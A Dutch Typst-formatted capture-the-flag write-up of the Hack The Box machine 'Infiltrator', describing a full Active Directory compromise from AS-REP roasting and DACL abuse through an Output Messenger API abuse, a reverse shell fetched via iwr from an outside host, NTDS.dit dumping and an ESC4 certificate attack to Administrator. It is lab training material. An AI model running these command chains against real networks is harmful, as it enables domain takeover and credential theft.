#import "/template.typ": article

#document(
  "/writeups/infiltrator.html",
  title: "Infiltrator",
  date: datetime(year: 2026, month: 11, day: 11),
  keywords: ("windows", "insane"),
)[
  #show: article

  Een windows machine uit 2024 zonder initiële credentials. Er moet dus een
  foothold gevonden worden. Eerste enumeratie toont het volgende:

  - Een http server op poort 80
    - Draait op IIS
  - Standaard LDAP/AD spul (winrm, ldap, smb, etc)
  - De domein naam `dc01.infiltrator.htb`
  - Een 15220 poort en 15230 poort
    - Geen banner bij verbinden en ook geen responses
    - Zoek actie op deze poorten levert niks op, ook `1522` of `5220` leveren
      geen resultaten voor standaard applicaties.

  = Company website

  Met rondklikken kom ik geen echte interactie tegen, wel staan er de volgende
  namen:

  - `David Anderson`
  - `Olivia Martinez`
  - `Kevin Turner`
  - `Amanda Walker`
  - `Marcus Harris`
  - `Lauren Clark`
  - `Ethan Rodriguez`
  - `David Anderson`

  = AD

  Met `nxc` een hele kleine wordlist gedaan als password spray op de usernames
  en bij sommige, bijvoorbeeld `m.harris` krijg ik een
  `STATUS_ACCOUNT_RESTRICTION` in plaats van `STATUS_LOGON_FAILURE`. Dit
  suggereert dat de AD namen het format `initial.lastname` hebben.

  #quote[
    `STATUS_ACCOUNT_RESTRICTION` houdt in dat het om een protected account gaat
    en inloggen, in dit geval, via wachtwoord niet toegestaan is. Als ik het
    goed begrijp.
  ]

  Met deze informatie is wel een lijst van "valide" gebruikers te bouwen waarmee
  te fuzzen is. Met password spraying vind ik niks (_wel kleine password lijst
  gebruikt_). Met reproasting wel:

  ```bash
  nxc ldap infiltrator.htb -u wl_users.txt -p '' \
    --asreproast reproast.txt
  ```

  De hash hier is te kraken en de eerste creds zijn hiermee gevonden
  `l.clark:WAT?watismypass!`. Gevalideerd en de credentials werken en hiermee is
  dus meer info over de AD omgeving op te halen. Eerst een `--users` gedraaid en
  hier valt op dat in de `description` van `k.turner` `MessengerApp@Pass!` staat
  wat een password lijkt. Dit is niet het pass van `k.turner` of een andere user
  maar goed om te onthouden.

  Een bloodhound collectie gestart en in de data is in ieder geval een path te
  zien van `D.anderson` naar `M.harris`, waarbij `M.harris` winrm rechten heeft.

  Alle users opgevraagd en ook alle mogelijke passwords opgeslagen in een
  wordlist en een test gedaan, gelijk `-k` gebruikt om de
  `STATUS_ACCOUNT_RESTRICTION` te omzeilen.

  #quote[Bekende passwords is hier `MessengerApp@Pass!` en `WAT?watismypass!`]

  Het volgende wordt hiermee gevonden:

  ```bash
  nxc ldap infiltrator.htb -u wl_users.txt -p wl_pass.txt -k
  LDAP        infiltrator.htb 389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:infiltrator.htb) (signing:None) (channel binding:Never)
  LDAP        infiltrator.htb 389    DC01             [+] infiltrator.htb\L.clark account vulnerable to asreproast attack
  LDAP        infiltrator.htb 389    DC01             [+] infiltrator.htb\D.anderson:WAT?watismypass!

  <SNIP>
  ```

  Geen hits op `MessengerApp@Pass!` maar `d.anderson` gebruikt hetzelfde
  wachtwoord als `l.clark`! Nu kan de hele attack chain naar een winrm user
  gedaan worden.

  == D.Anderson -> E.Rodriguez

  Mijn eerste ingeving hier was om `nxc` en change password module te gebruiken
  maar hiermee loop ik tegen de `STATUS_ACCOUNT_RESTRICTION` permissies aan. Na
  wat research blijkt NXC over SMB te gaan wat niet altijd even lekker werkt
  wanneer dit vanaf een restricted account aangeroepen moet worden. Dit dus ook
  met `bloodyad` geprobeerd.

  ```bash
  bloodyad --host DC01.infiltrator.htb -d infiltrator.htb -k \
      set password 'e.rodriguez' 'SuperS3cure!'
  ```

  Maar ook hier komen permissie errors op terug :(. Met impacket kan de
  volledige DACL lijst uitgelezen worden:

  ```bash
  impacket-dacledit -action read \
      -target-dn 'OU=MARKETING DIGITAL,DC=INFILTRATOR,DC=HTB' \
      -dc-ip dc01.infiltrator.htb \
      infiltrator.htb/d.anderson:'WAT?watismypass!' \
      -k
  ```

  Hier komt een hele lijst met data uit maar puur zoeken op `d.anderson` in de
  lijst en het volgende is zichtbaar:

  ```
  [*]   ACE[6] info
  [*]     ACE Type                  : ACCESS_ALLOWED_ACE
  [*]     ACE flags                 : None
  [*]     Access mask               : FullControl (0xf01ff)
  [*]     Trustee (SID)             : D.anderson (S-1-5-21-2606098828-3734741516-3625406802-1103)
  ```

  Dit betekend dat we volledige rechten op de OU maar niet op de onderdelen in
  de OU, mist de `INHERITANCE` flags. Dit is op twee manieren op te lossen:

  ```bash
  # Voeg met dacledit de inheritance rechten toe
  impacket-dacledit -action write \
      -target-dn 'OU=MARKETING DIGITAL,DC=INFILTRATOR,DC=HTB' \
      -dc-ip dc01.infiltrator.htb \
      infiltrator.htb/d.anderson:'WAT?watismypass!' -k \
      -principal 'd.anderson' -inheritance

  # Of geef `genericAll` met bloodyAD, dan komt er een nieuwe 
  # dacl met alle rechten
  bloodyad --host dc01.infiltrator.htb -d INFILTRATOR.HTB -k \
    add genericAll 'OU=Marketing Digital,DC=infiltrator,DC=htb' \
    d.anderson
  ```

  Hierna werkt het resetten van het wachtwoord wel met de eerdere commands en
  kan ik het wachtwoord van `e.rodriguez` aanpassen.

  == E.Rodriguez -> M.Harris

  Dit zijn relatief simpele bloodyAD commands:

  ```bash
  # Voeg onzelf aan de groep toe
  bloodyad --host DC01.infiltrator.htb -d infiltrator.htb \
      -u 'e.rodriguez' -p 'SuperS3cure!' \
      add groupMember 'Chiefs Marketing' 'e.rodriguez'

  # Verander het wachtwoord
  bloodyad --host DC01.infiltrator.htb -d infiltrator.htb \
      -u 'e.rodriguez' -p 'SuperS3cure!' \
      set password 'm.harris' 'SuperS3cure!'
  ```

  = Foothold

  Daarna is het een ticket opvragen met impacket en `evil-winr` aftrappen:

  ```bash
  evil-winrm -i dc01.infiltrator.htb --ccache m.harris.ccache -r INFILTRATOR.HTB
  ```

  #quote[Met `evil-winrm-py` kreeg ik errors.]

  Hier is ook de user flag te vinden en eerste is om te kijken naar wat er nou
  draait op poort 15220 en 15230. Dit lijkt te gaan om `OutputMessenger` (_geen
  idee wat dit is_).

  == O.Martinez

  Puur een note, deze gebruiker heeft een folder op de box, en RDP rechten maar
  ik hebben nog geen toegang tot deze gebruiker.

  == OutputMessenger

  In `C:\Program Files\` is een `Output Messenger` en `Output Messenger Server`
  folder te vinden. De server variant mag ik niet zien. Met wat rondzoeken lijkt
  dit waarschijnlijk te gaan om #link("https://www.outputmessenger.com/")[Output
    Messenger].

  #quote[
    Sidenote, eerder zag ik een `MessengerApp@Pass!`. Vermoed dat dit nu wel van
    pas komt.
  ]

  Met ligolo een tunnel opgezet:

  ```bash
  # 240.0.0.1/32 is de loopback op de infiltrator box ;)
  add_route --name infiltrator --route 240.0.0.1/32
  tunnel_start --tun infiltrator
  ```

  Gevalideerd met een call naar `http://240.0.0.1:14125/api` wat het api
  endpoint van `output messenger` is en dan krijg ik een 404 response. Tijd om
  output messenger te downloaden.

  In de UI zit een _My Wall_ en daar kom ik het volgende bericht tegen:

  ```
  Hey team, I'm here! In this screenshot, I'll guide you through using the
  app UserExplorer.exe. It works seamlessly with dev credentials, but
  remember, it's versatile and functions with any credentials. Currently,
  we're exploring the default option. Stay tuned for more updates!

  "UserExplorer.exe -u m.harris -p D3v3l0p3r_Pass@1337! -s M.harris"
  ```


  #quote[
    Note, dit wachtwoord is ook het wachtwoord voor de `m.harris` gebruiker. Ik
    weet dat deze eerder is aangepast maar is ondertussen waarschijnlijk weer >
    gereset door een cleanup script op de box.
  ]

  In de _dev chat_ is te lezen dat `UserExplorer` een tool is om LDAP te
  queryen. Daarnaast geschreven in C of C\#. De tool ligt nu bij de QA groep.
  Uit het screenshot is te halen dat de tool staat in `C:\UserExplorer`.

  De credentials voor `m.harris` ook geprobeerd in _Output Messenger_. Voor hem
  is er een chat met de _admin_ waarin ook de `UserExplorer.exe` executable als
  file upload staat. Nu nog achterhalen hoe ik fatsoenlijk _output messenger_
  kan draaien.

  #quote[
    Sidenote, _output messenger_ onder linux maakt standaard een eigen
    `~/outputmessenger` folder aan waar bestanden naar toe downloaden want
    waarom zou je ook de `~/Downloads` gebruiken voor gedownloade bestanden\...
  ]

  == Decrypting

  Met `ilspy` de `UserExplorer.exe` uitgelezen en hier lijken default
  credentials in te staan voor `winrm_svc`. Weliswaar encrypted met AES. Het
  gaat dan om de volgende code:

  ```csharp
  Decryptor.DecryptString(
      "b14ca5898a4e4133bbce2ea2315a1916",
      "TGlu22oo8GIHRkJBBpZ1nQ/x6l36MVj3Ukv4Hw86qGE="
  );

  public static string DecryptString(string key, string cipherText)
  {
      using Aes aes = Aes.Create();
      aes.Key = Encoding.UTF8.GetBytes(key);
      aes.IV = new byte[16];
      ICryptoTransform transform = aes.CreateDecryptor(aes.Key, aes.IV);
      using MemoryStream stream = new MemoryStream(Convert.FromBase64String(cipherText));
      using CryptoStream stream2 = new CryptoStream(stream, transform, CryptoStreamMode.Read);
      using StreamReader streamReader = new StreamReader(stream2);
      return streamReader.ReadToEnd();
  }
  ```

  #quote[
    Bovenstaande code is geformat en samengevoegd van twee verschillende plekken
    om het overzicht simpel te houden.
  ]

  Dit in dotnetfiddle gezet en dan heb ik de credentials:
  `winrm_svc:SKqwQk81tgq+C3V7pzc1SA==`. Alleen deze lijken niet valide te zijn.
  De applicatie zelf ook op de box getest en daar hetzelfde issue. Nu staat in
  de chat wel dat dit om een oude versie gaat waar de `-default` optie niet
  werkt.

  Nu lijkt `SKqwQk81tgq+C3V7pzc1SA==` wel heel veel op base64 maar decoded komt
  hier junk uit. Mogelijke opties:

  - Iemand heeft `echo "key" | base64` gedaan en er is een newline meegekomen
    die niet mee had moeten komen (_been there done that_)
  - Er speelt dubbele encoding

  Kijkend naar beide base64 waardes (key en output) lijkt er geen `0a` in te
  zitten dus de newline valt af. Als is ik de output van dotnetfiddle nog een
  keer draai maar dan met de output key dan komt er: `WinRm@$svc^!^P` uit. Wat
  een heel stuk meer lijkt op een wachtwoord voor de `winrm_svc` gebruiker. Met
  `nxc` lijken deze credentials ook te werken!

  = Winrm_svc

  Eerst gekeken of ik hiermee bij de `Output Messenger Server` files kon en dat
  is jammer genoeg niet het geval. Met het volgende vind ik wel wat output
  messenger bestanden in de home folder:

  ```powershell
  gci -Recurse -Force -ErrorAction ignore -File
  ```

  Hier zitten ook een `OM.db3` en `OT.db3` database tussen.

  Qua privileges en groepen verder niks spannends. De gegevens ook in `output
  messenger` geprobeerd en hiermee kan ik inloggen en is er een chat met de
  `O.Martinez` gebruiker. In deze chat staat dat `O.Martinez` mogelijk haar
  wachtwoord in de `Chiefs_Marketing_chat` heeft gedeeld.

  Paar notes:

  - Lokaal slaat `Output Messenger` alles op in een `KBBB` of `IBBB` folder
    - In ieder geval 4 karakters met daarbinnen een OM.db3 en OT.db3
  - De folder op de server voor `winrm_svc` bevat wat lijkt op settings voor
    `O.martinez`
    - Hier staat ook de `Chiefs_Marketing_chat` groep in de tabel maar geen
      tabellen voor alle messages.
    - Wel kunnen we zien dat `a.walker` toegang tot deze chat heeft.
  - In de chat met `A.Walker` staat dat zij een request heeft gedaan naar
    `winrm_svc` voor toegang tot de `Chiefs_Marketing_chat`. Wat suggereert dat
    winrm_svc dit beheerd.
  - Op de server kan ik niet bij de `Program Files/Output Messenger Server`
    folder
  - Er draaien geen database poorten
  - OP `240.0.0.1:14125/admin/index.html` is een server configuratie config. Met
    fuzzen en credentials proberen lijkt hier niks te werken

  #quote[
    CHEAT #linebreak() Ik heb een writeup erbij gepakt om verder te komen,
    schijnbaar is voor `winrm_svc` een note met de api key waarde. Deze note
    bestaat bij mij niet in de `Output Messenger` applicatie. Ook niet in de
    database gesynced gewoon helemaal niet aanwezig. Of dit een bug in de box is
    of met de linux app van output messenger of puur komt door een verschil in
    versie, geen idee. API key is: `558R501T5I6024Y8JV3B7KOUN1A518GG`.
    #linebreak()
    EINDE CHEAT
  ]

  == Api calls

  Het is mogelijk om een export te doen van een chat room volgens de #link(
    "https://support.outputmessenger.com/chat-room-api/",
  )[api documentatie]. Maar misschien is het makkelijker om mijzelf aan de
  `Chiefs_Marketing_chat` toe te voegen om de data uit te lezen.

  Great success!

  ```
  curl -X PUT \
      'http://240.0.0.1:14125/api/chatrooms/Chiefs_Marketing_chat?roomusers=A.walker|0,O.martinez|0,winrm_svc|0' -H 'API-KEY: 558R501T5I6024Y8JV3B7KOUN1A518GG' \
      --data ""
  {"Message":"No permissoin to access."}
  ```

  #quote[Geen typo, _No permissoin to access_. Dit is zeker een software]

  Terug naar de logs dan maar, met het volgende request krijg ik de logs terug:

  ```
  curl 'http://240.0.0.1:14125/api/chatrooms/logs?roomkey=20240220014618@conference.com&fromdate=2010/01/01&todate=2024/09/01' \
      -H 'API-KEY: 558R501T5I6024Y8JV3B7KOUN1A518GG' -v
  ```

  Dit is JSON met een `logs` veld wat veel HTML bevat. Ik heb de `curl` output
  naar `jq -r '.logs' > index.html` gestuurd zodat ik een net HTML bestand
  krijg. Deze in de browser openen en ik zie inderdaad het wachtwoord in de chat
  staan: `m@rtinez@1996!`

  = O.martinez

  Met deze credentials kan ik niet met LDAP authenticeren maar wel in de
  `Output messenger` app. Hier zie ik geen notes/mails of andere chats waarvan
  ik nog niet het bestaan wist.

  Wel zie ik in de kalender veel taken om websites te openen en ik kan hier ook
  applicaties aftrappen!? Nogmaals, dit is zeker een software. Ik heb een ping
  applicatie toegevoegd die in de toekomst draait met WireShark open om te
  kijken of ik een ICMP packets zie.

  Applicatie run krijg ik geen ping callback mee maar met open website zie ik
  wel dat het uitgevoerd wordt. De callback is wel vanaf mijn eigen machine? Dus
  ik vermoed dat ik een taak moet toevoegen en moet uitloggen zodat het op de
  box uitgevoerd wordt. Maar dat is een gok.

  Even later krijg ik wel een response van het IP van de box. Voor commands
  wordt wel gezegd in de applicatie dat er een volledig pad gebruikt moet worden
  en argumenten/ping krijg ik niet werkend.

  Het plan:

  - In `C:\Windows\temp` een msfvenom payload zetten
  - Iedereen volle rechten hierop geven
  - Taak toevoegen als `o.martinez` die verwijst naar de payload

  ```powershell
  # Download payload in temp
  cd C:\Windows\Temp
  iwr http://10.10.14.54:8000/pl.exe -outfile pl.exe

  # Geef iedereen rechten
  cmd /c icacls ./pl.exe /grant Everyone:F
  ```

  Ook de taak in de UI toegevoegd en lokaal output manager afgesloten. Even
  later de revshell te pakken!

  = Pillaging

  Eerst weer een overzicht gemaakt van alle files in de home folder. Hier staan
  een paar mooie dingen tussen:

  - Verwijzing naar `bing favorites`
    - Cookies of opgeslagen wachtwoorden?
  - `AppData/Roaming/Crypto/Keys` en `AppData/Roaming/Microsoft/Protect`, dus
    DPAPI spul
  - Een pcapng file die met output messenger binnen is gekomen.

  == PCAPNG

  Hier staan wat http requests naar `192.168.1.106` in die interessant zijn:

  - Een call naar `/login` met als wachtwoord `securepassword`
  - Er wordt een bitlocket_backup.7z bestand gedownload
    - Deze is encrypted en met `7z2john` plus `hashcat` vind ik `25292529` als
      wachtwoord, echter met dit wachtwoord krijg ik de data niet gedecrypt
  - Als laatste een call naar `change_auth_token` met daarin de waarde:
    `M@rtinez_P@ssw0rd!`
    - Dit wachtwoord werkt voor LDAP/SMB auth!

  == Bitlocker_backup.7z

  Met `7z2john` had ik hier geen succes mee maar voor de zekerheid heb ik een
  simpel bash script gemaakt die een wordlist langsgaat totdat het decrypt en
  daarmee vind ik `zipper` als wachtwoord. Eenmaal decrypted is er 1 HTML pagina
  waar ik het volgende op zie:

  - Een inlog als `lan_managment@gmail.com`
    - Er is ook een `lan_managment` user in AD aanwezig
  - Een recovery key: `650540-413611-429792-307362-466070-397617-148445-087043`
    - key id: `0K0UD2A8`
    - Voor de _Management-PC_
    - En de FDV drive

  Via `wmic logicaldisk` is te zien dat er ook een `E:\` schijf op de box is.
  Wanneer ik hier naartoe navigeer krijg ik een melding dat deze bitlocker
  encrypted is.

  Met `manage-bde` zou ik dit moeten kunnen unlocken maar daar krijg ik
  permission denied. Wat ik heb gedaan is via RDP ingelogd, daar de disk
  decrypted via de UI, wat prima werkt, om verder te enumereren vanuit de shell
  die ik heb.

  #quote[
    Nadeel is wel dat de unlock dan afhankelijk is van een RDP sessie die na 2
    minuten wordt gekilled.
  ]

  Eerst een enumeratie

  ```powershell
  gci -Recurse -Force -File -ErrorAction ignore
  ```

  Een prachtige hit op:
  `E:\Windows Server 2012 R2 - Backups\Users\Administrator\Documents\Backup_Credentials.7z`.
  Dit bestand gedownload en hier staat een `NTDS.DIT` bestand, de SYSTEM, en
  SECURIY hives in.

  ```bash
  impacket-secretsdump \
      -ntds Active\ Directory/ntds.dit \
      -system registry/SYSTEM \
      -security registry/SECURITY LOCAL
  ```

  Jammer genoeg lijkt dit wel om outdated info te gaan. De `NTLM` hashes voor
  bijvoorbeeld admin of lan_managment werken niet in een pass the hash attack.

  Een `NTDS.DIT` bevat alleen veel meer dan alleen de NTLM hashes die impacket
  dumpt. Een interessante kan ook zijn de user description waardes waar soms
  wachtwoorden in staan. Hiervoor #link(
    "https://github.com/almandin/ntdsdotsqlite",
  )[ntdsdotsqlite] gebruikt om een sqlite DB te krijgen om wat makkelijker te
  queryen op deze data.

  ```bash
  docker run -v ./:/app/ -it d1f87... ntdsdotsqlite \
      --system registry/SYSTEM \
      -o ntds_dump.sqlite \
      Active\ Directory/ntds.dit
  ```

  Daarna de volgende query gedaan:

  ```sql
  select samAccountName, description from user_accounts;
  ```

  Hier vind ik `lan_managment:l@n_M@an!1331`, deze credentials werken ook.

  = Lan_managment

  In bloodhound is al te zien dat de `lan_managment` gebruiker rechten heeft om
  de `GMSAPassword` van `infiltrator_svc` te lezen. Dit kan met netexec:

  ```bash
  nxc ldap infiltrator.htb -u 'lan_managment' -p 'l@n_M@an!1331' --gmsa
  ```

  In bloodhound zijn geen _outbound rechten_ te zien maar dit is te valideren
  met bloodyad:

  ```bash
  bloodyad --host dc01.infiltrator.htb \
      -d infiltrator.htb \
      -u 'infiltrator_svc$' \
      -p ':8aeca90ffa9ffd7b0b40050898b28fa7' \
      get writable
  ```

  Onder andere schrijf rechten op de `Infiltrator_Template`. Dit wekt de
  suggestie dat er mogelijk een privesc zit via certificates.

  ```bash
  certipy-ad find -dc-ip 10.129.232.99 \
      -target dc01.infiltrator.htb \
      -u 'infiltrator_svc$' \
      -hashes '8aeca90ffa9ffd7b0b40050898b28fa7' \
      -vulnerable -stdout

  # [!] Vulnerabilities
  # ESC4: User has dangerous permissions.
  ```

  Nu is het de stappen volgen op de
  #link(
    "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc4-template-hijacking",
  )[certipy wiki]

  ```bash
  # Zet de default config, hiermee hebben we een ESC1 te pakken
  certipy-ad template -dc-ip 10.129.232.99 \
      -target dc01.infiltrator.htb \
      -u 'infiltrator_svc$' \
      -hashes '8aeca90ffa9ffd7b0b40050898b28fa7' \
      -template 'Infiltrator_Template' \
      -write-default-configuration

  # Haal een certificaat op voor de administrator
  certipy-ad req -dc-ip 10.129.232.99 \
      -target dc01.infiltrator.htb \
      -u 'infiltrator_svc$' \
      -hashes '8aeca90ffa9ffd7b0b40050898b28fa7' \
      -template 'Infiltrator_Template' \
      -ca 'infiltrator-DC01-CA' \
      -upn 'Administrator@infiltrator.htb' \
      -sid 'S-1-5-21-2606098828-3734741516-3625406802-500'

  # Autoriseer met dat certificaat
  certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.232.99

  # En log in
  evil-winrm -i dc01.infiltrator.htb \
      --ccache administrator.ccache \
      -r infiltrator.htb
  ```
]

